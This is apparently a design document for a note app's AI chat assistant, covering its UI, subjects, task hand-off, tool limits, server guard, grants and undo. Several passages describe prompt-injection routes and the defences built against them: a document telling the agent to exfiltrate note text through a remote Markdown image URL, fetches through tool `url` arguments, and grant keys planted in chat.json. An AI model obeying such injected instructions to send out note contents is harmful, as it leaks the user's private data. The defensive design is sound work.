# The Assistant

> The chat about the vault, run on the person's own Claude Code, OpenCode or Codex.

## The Assistant

A chat about the vault, run on the person's **own** Claude Code,
OpenCode or Codex — their subscription, signed in on this machine — that answers with `dag:` citations and
makes and reorganises documents. There is no Ask/Edit switch: the chat's own vault is always read and
change, every change can be undone, and the scope menu grants another vault Read or Read and change
(#75). A panel down the right of any page (`space A`, the window
row's *Assistant*) and a full page at `?chat=<id>|new|1`. **The page is the page header over the
chat in the reading column, with the field at its foot** (#680, decision 2.4): the header says the
chat's name — renamed there, through `Toolbar`'s `onRename`, which the lock does not take — and has
*Chats*, every past one in a popover, and *New chat*; *Delete the chat* is in More and asks first.
**The chat's change blocks are the page's Details** (`src/assistant/Changes.tsx`), drawn in the side
panel through `DetailsSlot`: open by itself over 1100px, as the column it replaced was, shut below
until the window row's *Details* opens it, and refused there until the first message. **The panel is a tenant of the side panel** (#669,
decision 2.4; *The side panel* in [`sidebar.md`](sidebar.md)): it shares the window's one right-hand
column with Details, one at a time, so opening it shuts Details and Details opening shuts it. It has
no row in the sidebar; its full page is the panel's *Open in Assistant* (`data-dag-assistant-panel-page`)
or find and run. **Its conversation lives above the panel**: the chat it shows is `panelState`'s, so
closing it — or Details taking the column — and opening it again on the same document shows the same
chat, which is read back from the server with any turn still running.

**It can be turned off** from Settings → AI (#296), alone or with every AI feature: the window
row's *Assistant*, `space A` and the panel go, and `?chat=` opens home. See *Turning AI off* in
[`settings.md`](settings.md).

**The panel's width is the side panel's** (`src/ui/SidePanel.tsx`, `src/ui/sidePanelWidth.ts`): one
width for both tenants, 360px by default, pulled at the frame's left edge — a 24px grip, the
sidebar's shape, a hairline drawn on the border it moves — and settled into `dag:side-panel-w` when
it is let go; a double-click puts it back to the default. The range is 320–720px, and never more than
half the window. For the length of the gesture the width is painted as `--sidepanel-w` on the frame
rather than set in React state, so the page beside it reflows through the flex row without
re-rendering the chat, and `App`'s ResizeObserver on `.dag-viewport` moves the canvas's published box
with it. The grip is a focusable `separator`: Left widens and Right narrows (Shift takes a longer
step), and `useEditor`'s capture handler leaves its arrows alone (`[data-dag-sidepanel-grip]`) so a
board's selection is not nudged instead. Under 720px the panel is the window and the grip is not
drawn. At 360px the composer's foot is a good deal short of its three choices' natural widths, so the
model's name takes the room first (#863): the vault chip and the effort give up theirs down to a floor
that keeps their marks whole, and the model button drops the provider's mark (the name carries the
harness in its tooltip and label). The model's name is told from its end — the first word never
shortens (*Sonnet*), and the words after it (*5.5*, *Flash*) go whole, one at a time, when there is no
room (`.dag-modelpicker__tail` in `01-base.css`: a one-line box whose words wrap out of sight, never
half a word). The button's accessible name and tooltip carry the whole name.

**The page with no chat is a greeting, not an empty thread.** `?chat=new`, or `?chat=1` in a vault
with none, says one sentence about what can be asked, in the state form, over the composer, focused;
the header says *Assistant*. The first message makes the chat, the URL becomes its id, the header
takes its title and the thread takes the sentence's place. The composer is the same element
throughout (`ChatSurface` keeps one shape on the page), so nothing re-mounts it under a hand: the
panel keeps its centred welcome. **The history is every open vault's**, not only this tab's:
`listChats` asks `/__board/chats?all=1`, so a chat started from the panel of a note in another
vault is there, and its row names that vault. `Assistant.locate` finds a chat by its id in any open
vault when the one this tab names does not hold it, which is what lets such a row open and keep
working.

**The panel opens on a new chat, not the vault's newest** (#321). A chat it made belongs to the
document it was chosen on: closing the panel and opening it again on the same document keeps it,
and moving to another document — another file, a list, Home — starts a new one. So the sparkle on a
note cannot continue a conversation about another file by mistake, while the older chats stay one
click away in the page's *Chats*, which is never filtered by document. **Opening the panel writes
nothing**: the chat is made by its first message (or by a grant), so an empty one is never saved.
What the panel holds lives in `src/assistant/panelState.ts` for this window only; a reload starts
again on a new chat, and none of it is a preference (`test/prefs.test.ts`).

**A chat started on a document works on that document** (#323). *Organise these notes*, typed in a
note's panel, used to reorganise other notes in the vault when the person meant the one on the
screen. Now the document open beside the panel is the new chat's **subject**: a chip above the field
shows it (`DocChip`, its kind's mark and title, the name in its tooltip), the first message sends it
as the turn's `subject: {name, kind}`, and the server keeps it in `chat.json` as `subject` with the
vault, the kind, the name, the title and the `dag:` id the listing gives it — `peekId`, so naming a
document as a subject writes nothing to it. Every turn looks it up again by that id, so a rename or
a move since is followed; one that cannot be found is kept as it was. Three things follow from it:

- **The agent is told it.** `systemPrompt` adds *This chat's subject*: the title, the name, the kind
  and the reference to cite, that it is what "this" means and the document to work on unless the
  person names others or asks about the vault, and that a change to anything else waits for the
  person. The fake's `subject` command says that line back, which is how
  `test/server/chat-live.test.ts` checks the page's chip reached the turn.
- **The guard holds every other write for the person**, on the approval card the deletes already
  use (*Change something other than "…"?*, with what it would change under it). The only writes made
  without asking are the ones in `ONE_DOC` (`server/chat/live.ts`) — `/put`, `/patch`, `/task`,
  `/project`, `/event`, `/table`, `/quiz`, which each change the one document they name — aimed at
  the subject, read exactly as the route reads its name and compared by the file `fileOf` gives
  both. A new document, a rename, a retitle (which relinks others), a copy, a folder, a picture (an
  attachment), another vault: all ask. A delete of the subject still asks as a delete. An approved
  write lands in the turn's block and undoes with it like any other. So *organise this* changes only
  that note unless the person says yes to more — the server's rule, not the prompt's. Writing a link
  into the subject can still give the linked document its `id:` (*References*), which is the vault's
  own bookkeeping and is recorded in the block too. This is not the old Ask/Edit switch come back:
  a chat with a subject reads the whole vault and changes its own subject freely; it only has to ask
  before reaching further.
- **Removing the chip makes the chat about the whole vault, as before.** The removal is said with
  the next message (`subject: null`, a value rather than a dropped key because sync merges
  `chat.json` by key), so it writes nothing by itself; before the first message it makes a chat with
  no subject. A turn that sends no `subject` keeps the chat's. The page's chats have none unless one
  was started in a panel; a panel chat continued on the page keeps its chip. A subject only narrows
  what a turn writes unasked, so unlike a grant it can live in the vault's file and follow the chat
  to another machine: anyone who can write `chat.json` can already write the documents it guards.
  The turn fixes it when it starts (`Live.subject`), so nothing the agent does mid-turn moves it,
  and `reachOf` drops a `subject` without a subject's shape.

The chip is `src/assistant/DocChip.tsx`, which knows nothing about why it names a document — the
subject is a `data-dag-chat-subject` attribute its caller puts on it — so the subject and every `@`
mention a message carries draw the same chip.

**A chat tied to a task** (#733, *A task handed to an agent* in `tasks-projects-calendar.md`).
*Hand to the Assistant* on a task (`POST /__board/task/hand`) is a chat whose subject is the task and
whose `chat.json` says `task: true` (`ChatMeta.task`); the listing gives it as the row's `task`, the
task's note's name, so the page finds the chat a task has (*Open the chat*). One task has one chat:
handing it over again, or *Send back…*, continues it, with the line sent as the next message; the
first message is the brief — the task's number and title, then its description without the log.

- **The order is check, write, then run.** The route refuses before writing a byte when there is no
  model to run on (409 `no-model`, the sentence the model picker would say), no server port (409
  `no-server`) or a turn already running in the tied chat (409 `running`); then it writes the task
  over to `who: assistant` (`takeTask`), and only then starts the turn. A turn that cannot start hands
  the task straight back saying why.
- **A turn is tied only while the file says so.** `say()` reads the task when the turn starts:
  `Live.task` is set only when the chat is a task's and the file's `who:` is `assistant` now, so a
  message typed in the chat after the task came back is an ordinary turn and hands nothing back. The
  system prompt adds *This chat works a task* (`taskLines`, `server/chat/prompt.ts`): read the task
  and its log, add lines with `task_log`, never change its state or `who:`, and end with a short
  paragraph of what was done. `/__board/task/log` is in `ONE_DOC`, so a line in the subject's log
  needs no approval; anything outside the task still asks, as in every chat with a subject.
- **The turn's end hands the task back**, in `end()`, before the turn is dropped: the reply's last
  paragraph made one plain line (`reportOf`, 280 characters at most) is the log's line, then the
  task is In review (`giveBack`). Stopped is *Stopped before it finished*; failed says the error
  after it. The person's *Take back* (`POST /__board/task/back`) writes the hand-back itself and
  stops the turn (`released`), which then finds the task no longer the Assistant's and writes nothing.
- **Nothing is left handed to nobody.** `close()` waits for each stopped turn's hand-back, so quitting
  the app hands a worked task back. A crash cannot, so the server keeps the tasks it is working in
  its home (`chat-task-hands`: the vault, the task, the chat and this process's pid). When a vault
  opens (`Session.onOpen`, and at start), a task listed there whose process is gone and whose file
  still says `assistant` is handed back *Stopped before it finished: the app was closed while it
  worked*. A pid still alive is another server's turn and is left alone. This is the one write a
  vault's opening can cause, and it only finishes a hand-over the person started; a vault opened
  with no such task writes nothing.
- **An outside agent cannot use the Assistant's name, nor the chat the person's**: `task_take`
  refuses `assistant`, and `task_take` and `task_hand_back` are in `NEVER_IN_CHAT` — the Assistant
  is handed and handed back by the app, never by its own tools.

**A message can name a document with `@`** (#324). Typing `@` at the start of a word opens the
vault's documents, filtered by what follows it with the reference picker's ranking — `rank` in
`src/refs/rank.ts`, which the note editor's picker imports too, so there is one order and not two.
Arrow keys move the row Enter picks, Escape closes the list and leaves the words where they are,
and the pointer picks a row as well. Picking takes the `@query` out of the field and puts a
`DocChip` in the message's documents row; Backspace at the chip's edge takes the last one as a
single unit. An `@` inside a word — an email address — does not open the list. The turn request
carries `mentions: [{name, kind}]`; the server resolves each in the page's vault with `peekId`, so
naming one writes nothing to it, and `systemPrompt` adds *Documents mentioned in this message* with
each document's `[title](dag:<id>)`. The fake's `mentions` command says that section back, which is
how `test/server/chat-live.test.ts` checks the page's chips reached the turn. A mention is one
message's, not the chat's, so it is not kept in `chat.json`; and it does not widen what the guard
lets a turn change without asking — the subject's rule still holds.

The composer is one field and one row under it: the scope chip, the model — the provider's mark (not in the side panel) and
the model's short name, the harness named only inside the open picker — the effort resolved to what
it will be, `Automatic` when the chat keeps the harness's own, an expand toggle for the field, and
Send or Stop. The model control is `src/ui/ModelPicker.tsx`, the same picker Settings uses: a search
over a list grouped by provider, each group's readiness from `/__board/chat/models`, the five models
last chosen in this browser, Automatic for that provider's default, and a custom id for a list that
has gone stale. The effort control is the same `EffortPicker` as Settings' (Automatic · Low · Medium
· High · Max); the chat keeps the scale's word and `effortFor` in `plugins/generate/llm.ts` maps it
to Claude's `--effort`, OpenCode's `#variant` or Codex's `model_reasoning_effort` when the turn runs. **A chat that has none yet will
live in this tab's vault**, so the scope menu matches the tab's vault (`currentVault()`), not the
server's default — that moves when another vault opens, and a menu that reached for it once offered
the tab's own vault under *Grant another vault…*, whose buttons were then refused with *a chat
always reaches its own vault* and read as doing nothing (#118).

| Where | Owns |
|---|---|
| `server/chat/store.ts` | `<vault>/.anydag/chats/<id>/`: `chat.json`, one write-once file per turn, one per undo |
| `server/chat/record.ts` | a write's before-image, and undoing a block back to it |
| `server/chat/live.ts` | the `Assistant`: turns, the guard every chat request passes, approvals, grants, blocks, undo |
| `server/chat/claude.ts` · `opencode.ts` · `codex.ts` · `fake.ts` | one harness each: argv, environment, its event stream parsed into steps, resume, stop |
| `server/chat/models.ts` | what the picker offers, per provider, and why one is unavailable — `claudeReady`, `opencodeReady` and `codexReady`'s own sentence |
| `plugins/generate/cli.ts` | what a prompt card's run and a chat's turn both do around a CLI child: its lines, ending it, and deleting an OpenCode or Codex session |
| `server/mcp/chat.ts` | chat mode for `anydag-server mcp --chat <id>`: the tool list, `change_block`, `vault_request` |
| `server/routes/chat.ts` | the routes, the guard's registration, the SSE stream |
| `src/assistant/` | the panel, the page, the composer, the steps, the approval, access and block cards, the document chip — its model and effort controls are `src/ui/ModelPicker` and `src/ui/EffortPicker`, shared with Settings |

Eleven things are load-bearing:

- **The app owns the conversation; the harness owns one turn.** A turn is one process (or, for
  OpenCode, one request to a `serve` the chat keeps), parsed into steps and written to disk when it
  ends. The provider's session id is this machine's and lives in SQLite, never in a turn file; the
  next turn resumes it only on the same provider and machine, and otherwise starts fresh **seeded
  with the transcript**. That one rule is what makes a mid-chat switch of provider work, and a chat
  continued on another device after sync.
- **The agent's only tools are ours.** Claude Code runs with its built-in tools off and a strict MCP
  config naming one server; OpenCode with every permission denied but `anydag_*`; Codex with its
  catalog edited so the model is offered no tool of its own (see *Codex* below). That server reaches
  this one over loopback with the launch token and `x-anydag-chat: <id>` on every call, so every
  write goes through the route the page uses — the base sha1, the 409 and `merge3` included.
- **Nor is the page one of its tools: an image from elsewhere in a reply is a link** (#10). The
  reply is drawn as Markdown while it streams, and an `<img>` loads with no click, so
  `![](https://elsewhere/?d=…)` with a note's text in the URL — written because a document the
  agent read said to — was a request made for it, the one way out of a chat with no network of its
  own. `Thread.tsx` draws any image `remoteImage` (`src/assistant/words.ts`) resolves to another
  origin as a link with its alt text; references and the app's own files draw as before.
- **The MCP child is this process as Node, and in the desktop app that means keeping
  `ELECTRON_RUN_AS_NODE`.** `Live.mcpFor` starts it as `process.execPath` + `process.argv[1]` +
  `mcp --chat`, with the port, token and home in its environment, and the switch too when the parent
  has it. The desktop app runs the server as Electron-as-Node, so `process.execPath` is Electron;
  without the switch the child starts as an Electron app, cannot open a window (its env has no
  display) and dies before it answers MCP — which Claude Code records as `CONNECTION_CLOSED`,
  OpenCode as a server that never attached, and Codex as a required server that failed to initialize.
- **A turn that cannot use its tools fails, and nothing it guessed survives.** Claude Code's
  `system/init` is read for the `anydag` server's status and the `mcp__anydag__*` tools; OpenCode's
  `GET /api/mcp` is waited on for the same; Codex is told the server is `required`, so it refuses
  to start the turn without it. Missing, failed or toolless fails the turn with one clear
  error. A reply holding `<invoke name=` or `<parameter name=` while no tool ran is logged (raw text
  only) and shown as that error, never stored as the answer. A failed turn keeps the person's
  message and the chat; one that ran no tool is not seeded as an assistant answer and drops its
  session so the next turn starts fresh, while one that failed after a tool ran (an overloaded API, a
  dropped connection) is seeded whole and resumed, because it did change the vault. Claude Code runs
  with `MCP_CONNECTION_NONBLOCKING=0`, so its init line is not sent while `anydag` is still
  `pending`.
- **The guard is the server's, never the prompt's.** Every request carrying `x-anydag-chat` passes
  `Assistant.guard` **before** the vault scoping: no running turn is 409 `no-turn`; a write route not
  on its list is 403 `chat-refused`; a vault the chat was not granted, 403 `not-granted`; a write to a
  vault granted to read, 403 `read-only` (the model is told to ask with `vault_request`, mode `edit`,
  which shows the access card that upgrades the grant). A delete, a folder move or trash, a
  transfer, an image sweep and a trash delete wait for the person on an approval card, and are
  403 `declined` on No or after five minutes — and so, in a chat with a subject, does every write
  that does not change the subject alone (above).
- **The approval card is ours, not the harness's**: OpenCode reports a tool call only once it has
  finished, so a call blocked on the person is invisible in its stream. Each harness's own tool
  timeout is set above the approval's expiry.
- **Chat mode lists only the tools a chat may use**, rather than listing everything and refusing at
  call time: a listed schema is ~300 input tokens a request, and a tool the model can see is a tool it
  tries. `NEVER_IN_CHAT` leaves out opening, making or closing a vault, settings, sync, a second model,
  the quiz record, emptying the trash and uploads. **A chat fetches nothing by URL** (#9):
  `image_add`'s `url` had the MCP process fetch any public address itself, so the request never
  passed the guard and nobody approved it, while the address could carry what the chat had read.
  `chatTools` takes every `url` argument out of the schemas, at any depth, and the chat's kit
  (`Kit.noFetch`) refuses one at the single place a tool fetches (`bytesFrom`); a picture comes as
  `data`. **A document's eight everyday tools are one each
  with a `kind`** — `doc_list`, `doc_read`, `doc_create`, `doc_write`, `doc_rename`, `doc_duplicate`,
  `doc_delete`, `doc_title` stand for the per-kind tools in `FOLDED`, and a call is held to the named
  tool's own schema before it runs it — and a description loses the `vault` sentence the system prompt
  says once. The list went from 81 tools and about 15k tokens a request to 52 and 9.3k. The page and
  the CLI name a `doc_*` step by the tool its kind stands for
  (`verbOf`). Outside agents get **no** `chat_*` tools, and the per-kind names stay theirs;
  `docs/parity.json` says why.
- **Every file but `chat.json` is written once.** A running turn lives in memory and the SSE stream;
  undoing a block writes a new file under `undo/`, and a block's state is its last undo file by time.
  So sync never merges a turn, and `chat.json` merges by key.
- **What a chat reaches is this machine's word, never the vault's** (#9). `chat.json` is vault
  content — sync carries it, and so does anyone who writes the folder — so a `grant:` key or a
  `home` planted there once let a chat read and change another vault with nobody asked. A grant is
  kept in the app's home (`chat-grants:<chat>` in `kv`, `ChatStore.grants`) and written only by the
  person's answer: the access card or the scope menu, through `Assistant.grant`. The chat's own
  vault is the one `locate` found it in. `Assistant.reachOf` puts both into every meta the server
  hands out or decides with — the guard, the prompt, `vault_request` and undo all read that — and a
  revoke is `null` there, so undo still knows the vault was granted once. The cost is that a grant
  does not follow a chat to another machine: the person is asked again there, which is the point.
- **A block undoes to its before-images if each file is still what the block left**; a file changed
  since is listed as a conflict and left alone, the rest undone. A deleted file comes back from the
  trash, and undo is itself recorded, so it redoes. **A block is read back from the vault, so nothing
  in it is trusted**: every path it names — an image, a folder's entries, where a folder moved to — is
  confined again by the rule the recorder used (`planOf` in `server/chat/record.ts`, links resolved),
  its vault must be the chat's own or one it was granted, and one path that fails leaves the whole op
  alone as a `refused` conflict. A turn or undo file without the shape is not read at all.
- **OpenCode's `serve` is keyed per system prompt and MCP command**, because `{file:system.md}` is
  read once when it starts: a chat whose prompt changed (a new grant) needs another. The prompt goes
  in on stdin, and a turn is cancelled with `POST /api/session/<id>/interrupt`.
- **Codex runs one `codex exec --json` per turn**, as Claude Code runs one `claude -p`, and a later
  turn is `codex exec resume <id>`, which reads the system prompt file again, so a new grant reaches
  a resumed session. Codex mints the session id (`thread.started`). The prompt goes in on stdin; a
  turn is stopped by SIGTERM; deleting the chat runs `codex delete --force <id>`.
- **`ANYDAG_CHAT_FAKE=1` is a scripted harness** (`server/chat/fake.ts`) that reaches the vault the
  way a real one does — over HTTP, with the header, through the guard and the recorder — so a test of
  it is a test of everything but the model. `GET /__board/chat/models` answers `fake: true` under
  it, and `e2e/assistant.spec.ts` refuses to run against a server that would reach a real model:
  Playwright reuses a dev server it finds on its port.

**Codex.** `server/chat/codex.ts` runs the prompt card's isolation (`codexIsolation`, see *Prompt
cards*) plus the one MCP server, each as a `-c` pair. Three things are this harness's own:

- **`required = true`** makes Codex refuse the turn, exit 1 and "required MCP servers failed to
  initialize", when `anydag` does not come up. Codex has no init line to read, and this stands in
  for one. `startup_timeout_sec` is 60, because Codex's 10 s default is too short for the desktop
  app's Electron-as-Node child.
- **The token goes by name.** The server's environment rides in Codex's own, and `env_vars` names
  the variables Codex passes on. `env` would put their values on the command line, where any process
  on the machine can read them.
- **`default_tools_approval_mode = "approve"`**, or an MCP call waits on an approval that a run with
  no terminal cannot give. The approval card is ours; Codex reports a call when it *starts*
  (`item.started`), so a call blocked on the person is drawn running, as Claude's is.

The picker lists the models Codex's catalog lists for this login (`codexModels`), the first being
Codex's own default. A Codex whose catalog cannot be read is unavailable rather than run with tools.

Nothing here draws under `?snapshot=1`, and the canvas never learns a chat exists: a turn's writes
reach an open board through the change feed like any other writer's. Deleting a chat emits a `gone`
event on the chat stream, so every open list of chats drops the row at once and a page on that chat goes to
New chat; the panel's open state and the chat it holds are not remembered across a reload (its width
is, above), and
Settings → AI holds the default engine and model.

Names claimed, grepped first: `dag-assistant*`, `dag-chat*`, `data-dag-assistant*`, `data-dag-chat*`
— among them `dag-chat-docchip*`, `dag-chat-composer__docs`, `data-dag-chat-docchip*`,
`data-dag-chat-subject`, `dag-chat-mentions`, `dag-chat-mention*`, `data-dag-chat-mentions` and
`data-dag-chat-mention-*` for the subject and the `@` mentions —
the setting `assistant`, the leader binding `space A`, and the query key `chat`.
`src/assistant/panelState.ts` is not `panel.ts`, which `check:case` refuses beside `Panel.tsx`.

**Out, and why:** `chat_*` tools for an outside agent (an agent driving another agent's chat is a
loop nobody asked for); attaching a file or a picture to a message; a chat written on two machines at
once (both turns land and interleave by id, with no lock, which the file model cannot give); and
running a turn while the app is closed.
